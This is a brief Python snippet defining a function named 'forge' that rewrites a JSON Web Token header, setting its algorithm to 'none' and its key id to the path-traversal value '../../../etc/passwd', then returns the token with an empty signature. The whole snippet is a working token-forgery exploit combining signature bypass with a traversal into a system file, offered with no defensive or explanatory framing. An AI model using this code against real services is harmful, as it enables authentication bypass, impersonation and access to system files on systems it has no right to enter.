import base64, json

def forge(h64, p64, kid="../../../etc/passwd"):
    h = json.loads(base64.urlsafe_b64decode(h64 + "=="))
    h["alg"] = "none"
    h["kid"] = kid
    nh = base64.urlsafe_b64encode(json.dumps(h).encode()).rstrip(b"=").decode()
    return f"{nh}.{p64}."
